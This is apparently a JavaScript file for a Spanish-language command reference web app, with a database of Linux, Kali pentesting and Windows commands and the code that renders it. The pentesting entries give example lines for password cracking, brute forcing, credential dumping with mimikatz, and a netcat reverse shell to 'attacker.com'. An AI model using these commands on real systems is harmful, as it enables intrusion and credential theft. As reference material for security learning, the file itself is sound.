// Commands database
const commands = [
    // Linux Commands
    {
        name: "ls",
        os: "linux",
        description: "Lista archivos y directorios en el directorio actual",
        syntax: "ls [opciones] [directorio]",
        example: "ls -la\nls -lh /home/user"
    },
    {
        name: "cd",
        os: "linux",
        description: "Cambia el directorio de trabajo actual",
        syntax: "cd [directorio]",
        example: "cd /home/user\ncd ..\ncd ~"
    },
    {
        name: "pwd",
        os: "linux",
        description: "Muestra la ruta completa del directorio actual",
        syntax: "pwd",
        example: "pwd"
    },
    {
        name: "mkdir",
        os: "linux",
        description: "Crea uno o más directorios",
        syntax: "mkdir [opciones] directorio...",
        example: "mkdir nueva_carpeta\nmkdir -p ruta/completa/carpeta"
    },
    {
        name: "rmdir",
        os: "linux",
        description: "Elimina directorios vacíos",
        syntax: "rmdir [opciones] directorio...",
        example: "rmdir carpeta_vacia\nrmdir -p ruta/carpeta/vacia"
    },
    {
        name: "rm",
        os: "linux",
        description: "Elimina archivos y directorios",
        syntax: "rm [opciones] archivo...",
        example: "rm archivo.txt\nrm -rf directorio/\nrm -i *.log"
    },
    {
        name: "cp",
        os: "linux",
        description: "Copia archivos o directorios",
        syntax: "cp [opciones] origen destino",
        example: "cp archivo.txt copia.txt\ncp -r directorio/ nuevo_directorio/"
    },
    {
        name: "mv",
        os: "linux",
        description: "Mueve o renombra archivos y directorios",
        syntax: "mv [opciones] origen destino",
        example: "mv archivo.txt nuevo_nombre.txt\nmv archivo.txt /otra/carpeta/"
    },
    {
        name: "find",
        os: "linux",
        description: "Busca archivos y directorios en el sistema",
        syntax: "find [ruta] [opciones] [expresión]",
        example: "find . -name \"*.txt\"\nfind /home -type f -size +100M"
    },
    {
        name: "grep",
        os: "linux",
        description: "Busca patrones de texto en archivos",
        syntax: "grep [opciones] patrón [archivo...]",
        example: "grep \"palabra\" archivo.txt\ngrep -r \"error\" /var/log/"
    },
    {
        name: "chmod",
        os: "linux",
        description: "Cambia los permisos de archivos y directorios",
        syntax: "chmod [opciones] modo archivo...",
        example: "chmod 755 script.sh\nchmod +x programa\nchmod -R 644 directorio/"
    },
    {
        name: "chown",
        os: "linux",
        description: "Cambia el propietario de archivos y directorios",
        syntax: "chown [opciones] [propietario][:grupo] archivo...",
        example: "chown usuario archivo.txt\nchown usuario:grupo directorio/\nchown -R usuario:grupo carpeta/"
    },
    {
        name: "ps",
        os: "linux",
        description: "Muestra procesos en ejecución",
        syntax: "ps [opciones]",
        example: "ps aux\nps -ef\nps -u usuario"
    },
    {
        name: "kill",
        os: "linux",
        description: "Termina procesos por PID",
        syntax: "kill [opciones] PID...",
        example: "kill 1234\nkill -9 1234\nkill -TERM 1234"
    },
    {
        name: "top",
        os: "linux",
        description: "Muestra procesos en tiempo real ordenados por uso de CPU",
        syntax: "top [opciones]",
        example: "top\ntop -u usuario\ntop -p 1234"
    },
    {
        name: "df",
        os: "linux",
        description: "Muestra el uso del espacio en disco",
        syntax: "df [opciones] [sistema_archivos...]",
        example: "df -h\ndf -T\ndf /home"
    },
    {
        name: "du",
        os: "linux",
        description: "Muestra el uso de espacio por directorio",
        syntax: "du [opciones] [directorio...]",
        example: "du -h\ndu -sh directorio/\ndu -h --max-depth=1"
    },
    {
        name: "tar",
        os: "linux",
        description: "Archiva y comprime archivos",
        syntax: "tar [opciones] archivo.tar archivos...",
        example: "tar -czf archivo.tar.gz directorio/\ntar -xzf archivo.tar.gz\ntar -tzf archivo.tar.gz"
    },
    {
        name: "wget",
        os: "linux",
        description: "Descarga archivos desde internet",
        syntax: "wget [opciones] URL",
        example: "wget https://ejemplo.com/archivo.zip\nwget -O nombre.zip https://ejemplo.com/archivo.zip"
    },
    {
        name: "curl",
        os: "linux",
        description: "Transfiere datos desde/hacia servidores",
        syntax: "curl [opciones] URL",
        example: "curl https://api.ejemplo.com\ncurl -O https://ejemplo.com/archivo.zip\ncurl -X POST -d \"data\" https://api.ejemplo.com"
    },

    // Pentesting Tools (Kali Linux)
    {
        name: "nmap",
        os: "linux",
        description: "Escáner de red y descubrimiento de servicios",
        syntax: "nmap [opciones] [objetivo]",
        example: "nmap -sS 192.168.1.1\nnmap -A -T4 target.com\nnmap -sU -p 53 8.8.8.8"
    },
    {
        name: "metasploit",
        os: "linux",
        description: "Framework de explotación y pentesting",
        syntax: "msfconsole",
        example: "msfconsole\nuse exploit/windows/smb/ms08_067_netapi\nset RHOSTS 192.168.1.100"
    },
    {
        name: "burpsuite",
        os: "linux",
        description: "Proxy de interceptación para testing de aplicaciones web",
        syntax: "burpsuite",
        example: "burpsuite\n# Configurar proxy en 127.0.0.1:8080"
    },
    {
        name: "john",
        os: "linux",
        description: "Cracker de contraseñas (John the Ripper)",
        syntax: "john [opciones] archivo_hash",
        example: "john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt\njohn --show hash.txt"
    },
    {
        name: "hashcat",
        os: "linux",
        description: "Herramienta avanzada de recuperación de contraseñas",
        syntax: "hashcat [opciones] hash wordlist",
        example: "hashcat -m 0 -a 0 hash.txt rockyou.txt\nhashcat -m 1000 ntlm.hash dict.txt"
    },
    {
        name: "aircrack-ng",
        os: "linux",
        description: "Suite de herramientas para auditoría de redes WiFi",
        syntax: "aircrack-ng [opciones] archivo.cap",
        example: "airmon-ng start wlan0\nairodump-ng wlan0mon\naircrack-ng -w wordlist.txt capture.cap"
    },
    {
        name: "sqlmap",
        os: "linux",
        description: "Herramienta automática de detección y explotación de SQL injection",
        syntax: "sqlmap [opciones] -u URL",
        example: "sqlmap -u \"http://target.com/page.php?id=1\" --dbs\nsqlmap -u \"http://target.com/page.php?id=1\" -D database --tables"
    },
    {
        name: "nikto",
        os: "linux",
        description: "Escáner de vulnerabilidades de servidores web",
        syntax: "nikto [opciones] -h host",
        example: "nikto -h http://target.com\nnikto -h https://target.com -p 443,8443"
    },
    {
        name: "hydra",
        os: "linux",
        description: "Herramienta de fuerza bruta para servicios de red",
        syntax: "hydra [opciones] servidor protocolo",
        example: "hydra -l admin -P passwords.txt ssh://192.168.1.1\nhydra -L users.txt -P pass.txt ftp://target.com"
    },
    {
        name: "gobuster",
        os: "linux",
        description: "Fuzzer de directorios, archivos y subdominios",
        syntax: "gobuster [modo] [opciones]",
        example: "gobuster dir -u http://target.com -w /usr/share/wordlists/dirb/common.txt\ngobuster dns -d target.com -w subdomains.txt"
    },
    {
        name: "dirb",
        os: "linux",
        description: "Escáner de directorios y archivos web",
        syntax: "dirb URL [wordlist] [opciones]",
        example: "dirb http://target.com\ndirb https://target.com /usr/share/dirb/wordlists/big.txt"
    },
    {
        name: "wpscan",
        os: "linux",
        description: "Escáner de seguridad para WordPress",
        syntax: "wpscan [opciones] --url URL",
        example: "wpscan --url http://target.com\nwpscan --url http://target.com --enumerate u,p,t"
    },
    {
        name: "netcat",
        os: "linux",
        description: "Herramienta de red para lectura/escritura de conexiones TCP/UDP",
        syntax: "nc [opciones] host puerto",
        example: "nc -l -p 4444\nnc target.com 80\nnc -e /bin/bash attacker.com 4444"
    },
    {
        name: "wireshark",
        os: "linux",
        description: "Analizador de protocolos de red",
        syntax: "wireshark [archivo.pcap]",
        example: "wireshark\nwireshark capture.pcap\ntshark -i eth0 -w capture.pcap"
    },
    {
        name: "masscan",
        os: "linux",
        description: "Escáner de puertos de alta velocidad",
        syntax: "masscan [opciones] rango_ip -p puertos",
        example: "masscan 192.168.1.0/24 -p80,443,22\nmasscan 10.0.0.0/8 -p1-65535 --rate=1000"
    },
    {
        name: "enum4linux",
        os: "linux",
        description: "Herramienta de enumeración para sistemas Linux/Windows",
        syntax: "enum4linux [opciones] target",
        example: "enum4linux 192.168.1.100\nenum4linux -a 192.168.1.100"
    },
    {
        name: "searchsploit",
        os: "linux",
        description: "Busca exploits en la base de datos Exploit-DB",
        syntax: "searchsploit [opciones] término",
        example: "searchsploit apache 2.4\nsearchsploit -m 12345\nsearchsploit --update"
    },
    {
        name: "responder",
        os: "linux",
        description: "Herramienta para envenenamiento LLMNR/NBT-NS",
        syntax: "responder [opciones] -I interfaz",
        example: "responder -I eth0 -rdw\nresponder -I wlan0 -v"
    },
    {
        name: "mimikatz",
        os: "linux",
        description: "Herramienta para extracción de credenciales (usar con wine)",
        syntax: "wine mimikatz.exe",
        example: "wine mimikatz.exe\n# privilege::debug\n# sekurlsa::logonpasswords"
    },
    {
        name: "binwalk",
        os: "linux",
        description: "Análisis de firmware y archivos binarios",
        syntax: "binwalk [opciones] archivo",
        example: "binwalk firmware.bin\nbinwalk -e firmware.bin\nbinwalk --dd='.*' firmware.bin"
    },

    // Windows Commands
    {
        name: "dir",
        os: "windows",
        description: "Lista archivos y directorios en el directorio actual",
        syntax: "dir [unidad:][ruta][archivo] [parámetros]",
        example: "dir\ndir /a\ndir C:\\Windows\\System32"
    },
    {
        name: "cd",
        os: "windows",
        description: "Cambia o muestra el directorio actual",
        syntax: "cd [/d] [unidad:][ruta]",
        example: "cd C:\\Users\\Usuario\ncd ..\ncd \\"
    },
    {
        name: "md",
        os: "windows",
        description: "Crea un directorio (mkdir también funciona)",
        syntax: "md [unidad:]ruta",
        example: "md nueva_carpeta\nmd C:\\temp\\carpeta"
    },
    {
        name: "rd",
        os: "windows",
        description: "Elimina un directorio",
        syntax: "rd [/s] [/q] [unidad:]ruta",
        example: "rd carpeta_vacia\nrd /s /q carpeta_con_contenido"
    },
    {
        name: "del",
        os: "windows",
        description: "Elimina uno o más archivos",
        syntax: "del [/p] [/f] [/s] [/q] nombres",
        example: "del archivo.txt\ndel /s *.tmp\ndel /f /q archivo_protegido.txt"
    },
    {
        name: "copy",
        os: "windows",
        description: "Copia uno o más archivos a otra ubicación",
        syntax: "copy [/d] [/v] [/n] [/y | /-y] [/z] [/a | /b] origen [/a | /b] [+ origen [/a | /b] [+ ...]] [destino [/a | /b]]",
        example: "copy archivo.txt copia.txt\ncopy *.txt C:\\backup\\"
    },
    {
        name: "xcopy",
        os: "windows",
        description: "Copia archivos y árboles de directorios",
        syntax: "xcopy origen [destino] [/parámetros]",
        example: "xcopy C:\\datos D:\\backup\\ /e /h /k\nxcopy archivo.txt D:\\backup\\ /y"
    },
    {
        name: "move",
        os: "windows",
        description: "Mueve archivos y renombra archivos y directorios",
        syntax: "move [/y | /-y] [unidad:][ruta]archivo1[,...] destino",
        example: "move archivo.txt nuevo_nombre.txt\nmove *.txt C:\\documentos\\"
    },
    {
        name: "ren",
        os: "windows",
        description: "Cambia el nombre de archivos",
        syntax: "ren [unidad:][ruta]archivo1 archivo2",
        example: "ren archivo.txt nuevo_nombre.txt\nren *.txt *.bak"
    },
    {
        name: "type",
        os: "windows",
        description: "Muestra el contenido de archivos de texto",
        syntax: "type [unidad:][ruta]archivo",
        example: "type archivo.txt\ntype C:\\Windows\\System32\\drivers\\etc\\hosts"
    },
    {
        name: "find",
        os: "windows",
        description: "Busca una cadena de texto en archivos",
        syntax: "find [/v] [/c] [/n] [/i] \"cadena\" [[unidad:][ruta]archivo[ ...]]",
        example: "find \"error\" logfile.txt\nfind /i \"warning\" *.log"
    },
    {
        name: "findstr",
        os: "windows",
        description: "Busca cadenas en archivos usando expresiones regulares",
        syntax: "findstr [/b] [/e] [/l] [/r] [/s] [/i] [/x] [/v] [/n] [/m] [/o] [/p] [/f:archivo] [/c:cadena] [/g:archivo] [/d:lista_dir] [/a:atrib_color] [cadenas] [[unidad:][ruta]archivo[ ...]]",
        example: "findstr \"error\" *.log\nfindstr /r \"[0-9]*\" archivo.txt"
    },
    {
        name: "tasklist",
        os: "windows",
        description: "Muestra una lista de procesos en ejecución",
        syntax: "tasklist [/s sistema [/u nombre_usuario [/p [contraseña]]]] [/m [módulo] | /svc | /v] [/fi filtro] [/fo formato] [/nh]",
        example: "tasklist\ntasklist /fi \"imagename eq notepad.exe\"\ntasklist /svc"
    },
    {
        name: "taskkill",
        os: "windows",
        description: "Termina o detiene un proceso en ejecución",
        syntax: "taskkill [/s sistema [/u nombre_usuario [/p [contraseña]]]] {[/fi filtro] [/pid id_proceso | /im nombre_imagen]} [/t] [/f]",
        example: "taskkill /pid 1234\ntaskkill /im notepad.exe\ntaskkill /f /im proceso.exe"
    },
    {
        name: "systeminfo",
        os: "windows",
        description: "Muestra información de configuración del sistema",
        syntax: "systeminfo [/s sistema [/u nombre_usuario [/p contraseña]]] [/fo {TABLE | LIST | CSV}] [/nh]",
        example: "systeminfo\nsysteminfo /fo csv"
    },
    {
        name: "ipconfig",
        os: "windows",
        description: "Muestra y configura información de red TCP/IP",
        syntax: "ipconfig [/allcompartments] [/? | /all | /renew [adaptador] | /release [adaptador] | /renew6 [adaptador] | /release6 [adaptador] | /flushdns | /displaydns | /registerdns | /showclassid adaptador | /setclassid adaptador [id_clase]]",
        example: "ipconfig\nipconfig /all\nipconfig /flushdns"
    },
    {
        name: "ping",
        os: "windows",
        description: "Verifica la conectividad de red IP",
        syntax: "ping [-t] [-a] [-n recuento] [-l tamaño] [-f] [-i TTL] [-v TOS] [-r recuento] [-s recuento] [[-j lista_host] | [-k lista_host]] [-w tiempo_espera] [-R] [-S srcaddr] [-c compartment] [-p] [-4] [-6] nombre_destino",
        example: "ping google.com\nping -t 8.8.8.8\nping -n 5 192.168.1.1"
    },
    {
        name: "netstat",
        os: "windows",
        description: "Muestra conexiones de red, tablas de enrutamiento y estadísticas",
        syntax: "netstat [-a] [-b] [-e] [-f] [-n] [-o] [-p protocolo] [-r] [-s] [-t] [-x] [-y] [intervalo]",
        example: "netstat -an\nnetstat -b\nnetstat -r"
    },
    {
        name: "sfc",
        os: "windows",
        description: "Comprobador de archivos del sistema",
        syntax: "sfc [/scannow] [/verifyonly] [/scanfile=<archivo>] [/verifyfile=<archivo>] [/offwindir=<directorio_windows_sin_conexión> /offbootdir=<directorio_arranque_sin_conexión>]",
        example: "sfc /scannow\nsfc /verifyonly"
    },
    {
        name: "chkdsk",
        os: "windows",
        description: "Comprueba un disco y muestra un informe de estado",
        syntax: "chkdsk [volumen[[ruta]archivo]] [/f] [/v] [/r] [/x] [/i] [/c] [/l[:tamaño]] [/b]",
        example: "chkdsk C:\nchkdsk C: /f\nchkdsk D: /r"
    }
];

// DOM elements
const searchInput = document.getElementById('searchInput');
const commandsGrid = document.getElementById('commandsGrid');
const filterButtons = document.querySelectorAll('.filter-btn');

// Current filter state
let currentFilter = 'all';
let searchTerm = '';

// Initialize the application
function init() {
    renderCommands(commands);
    setupEventListeners();
}

// Setup event listeners
function setupEventListeners() {
    // Search input
    searchInput.addEventListener('input', (e) => {
        searchTerm = e.target.value.toLowerCase();
        filterAndRenderCommands();
    });

    // Filter buttons
    filterButtons.forEach(btn => {
        btn.addEventListener('click', (e) => {
            // Remove active class from all buttons
            filterButtons.forEach(b => b.classList.remove('active'));
            // Add active class to clicked button
            e.target.classList.add('active');

            currentFilter = e.target.dataset.filter;
            filterAndRenderCommands();
        });
    });
}

// Filter and render commands based on current filter and search term
function filterAndRenderCommands() {
    let filteredCommands = commands;

    // Apply OS filter
    if (currentFilter !== 'all') {
        filteredCommands = filteredCommands.filter(cmd => cmd.os === currentFilter);
    }

    // Apply search filter
    if (searchTerm) {
        filteredCommands = filteredCommands.filter(cmd =>
            cmd.name.toLowerCase().includes(searchTerm) ||
            cmd.description.toLowerCase().includes(searchTerm) ||
            cmd.syntax.toLowerCase().includes(searchTerm)
        );
    }

    renderCommands(filteredCommands);
}

// Render commands to the grid
function renderCommands(commandsToRender) {
    if (commandsToRender.length === 0) {
        commandsGrid.innerHTML = `
            <div style="grid-column: 1 / -1; text-align: center; padding: 40px; color: var(--text-dim);">
                <h3 style="font-size: 1rem; margin-bottom: 10px;">No se encontraron comandos</h3>
                <p style="font-size: 0.6rem;">Intenta con otro término de búsqueda o filtro</p>
            </div>
        `;
        return;
    }

    commandsGrid.innerHTML = commandsToRender.map(cmd => `
        <div class="command-card">
            <div class="command-header">
                <h3 class="command-name">${cmd.name}</h3>
                <span class="command-os ${cmd.os}">${cmd.os}</span>
            </div>
            <p class="command-description">${cmd.description}</p>
            <div class="command-syntax">${cmd.syntax}</div>
            <div class="command-example">${cmd.example}</div>
        </div>
    `).join('');
}

// Add some animation on scroll
function addScrollAnimations() {
    const observer = new IntersectionObserver((entries) => {
        entries.forEach(entry => {
            if (entry.isIntersecting) {
                entry.target.style.opacity = '1';
                entry.target.style.transform = 'translateY(0)';
            }
        });
    }, {
        threshold: 0.1
    });

    // Observe command cards when they're added
    const cards = document.querySelectorAll('.command-card');
    cards.forEach(card => {
        card.style.opacity = '0';
        card.style.transform = 'translateY(20px)';
        card.style.transition = 'opacity 0.5s ease, transform 0.5s ease';
        observer.observe(card);
    });
}

// Initialize when DOM is loaded
document.addEventListener('DOMContentLoaded', init);

// Add scroll animations after commands are rendered
const originalRenderCommands = renderCommands;
renderCommands = function(commandsToRender) {
    originalRenderCommands(commandsToRender);
    setTimeout(addScrollAnimations, 100);
};